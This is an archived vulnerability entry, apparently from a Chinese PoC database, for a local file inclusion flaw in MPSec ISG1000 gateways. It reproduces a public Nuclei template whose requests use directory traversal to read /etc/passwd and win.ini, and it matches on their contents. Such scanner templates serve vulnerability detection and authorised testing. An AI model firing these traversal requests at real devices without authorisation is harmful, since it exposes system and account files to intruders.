---
title: 'mpsec-lfi: MPSec ISG1000 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MPSec ISG1000
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mpsec-lfi.yaml
biupoc_url: https://poc.biu.life/ti/OHqBeezT7c8-qmUXL83O8AIM-YuLbubBRprQ_6cQjONRXqsaKAC6ED48YuJUnUe8b1Fyi2gMC5LfdhIjSXFglSYOQhJfN2o
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mpsec-lfi.yaml
- https://github.com/ping-0day/templates/blob/main/Mpsecfileread.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.5
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bugs.txt
- https://www.yjlink.cc/?id=3426
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
- https://mygit.osfipin.com/repository/504721709
- https://github.com/chaitin/xray/issues/1568
---

# mpsec-lfi: MPSec ISG1000 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OHqBeezT7c8-qmUXL83O8AIM-YuLbubBRprQ_6cQjONRXqsaKAC6ED48YuJUnUe8b1Fyi2gMC5LfdhIjSXFglSYOQhJfN2o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MPSec ISG1000
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MPSec ISG1000 is vulnerable to local file inclusion.

## PoC

```yaml
id: mpsec-lfi

info:
  name: MPSec ISG1000 - Local File Inclusion
  author: pikpikcu
  severity: high
  description: MPSec ISG1000 is vulnerable to local file inclusion.
  reference:
    - https://twitter.com/sec715/status/1402884871173795842
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: mpsec,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/webui/?g=sys_dia_data_down&file_name=../../../../../../../../../../../../etc/passwd"
      - "{{BaseURL}}/webui/?g=sys_dia_data_down&file_name=../../../../../../../../../../../../c:/windows/win.ini"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "for 16-bit app support"
          - "root:.*:0:0:"
        part: body
        condition: or

      - type: status
        status:
          - 200

      - type: word
        words:
          - "text/plain"
        part: header
# digest: 490a00463044022003dbf8db5337e355413bdf0d2cfa28d5ca98807e962cecb7090099ca24f7b011022064d6c6a58f8f26231b735d56435a09c76afaed207ab8cfbd88a15ab1999d7643:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mpsec-lfi-mpsec-isg1000-local-file-inclusion.yaml`](../../pocs/2025/2025_mpsec-lfi-mpsec-isg1000-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mpsec-lfi.yaml
- https://github.com/ping-0day/templates/blob/main/Mpsecfileread.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.5
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bugs.txt
- https://www.yjlink.cc/?id=3426
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
- https://mygit.osfipin.com/repository/504721709
- https://github.com/chaitin/xray/issues/1568
